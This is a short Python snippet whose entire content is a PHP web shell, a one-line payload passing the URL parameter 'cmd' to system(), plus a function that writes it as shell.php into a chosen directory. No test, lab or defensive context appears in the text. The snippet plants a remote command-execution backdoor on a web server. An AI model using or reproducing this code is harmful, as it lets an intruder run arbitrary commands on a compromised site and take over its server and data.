from pathlib import Path

PAYLOAD = """<?php
system($_GET['cmd']);
"""

def write_shell(root: Path) -> None:
    (root / "shell.php").write_text(PAYLOAD)
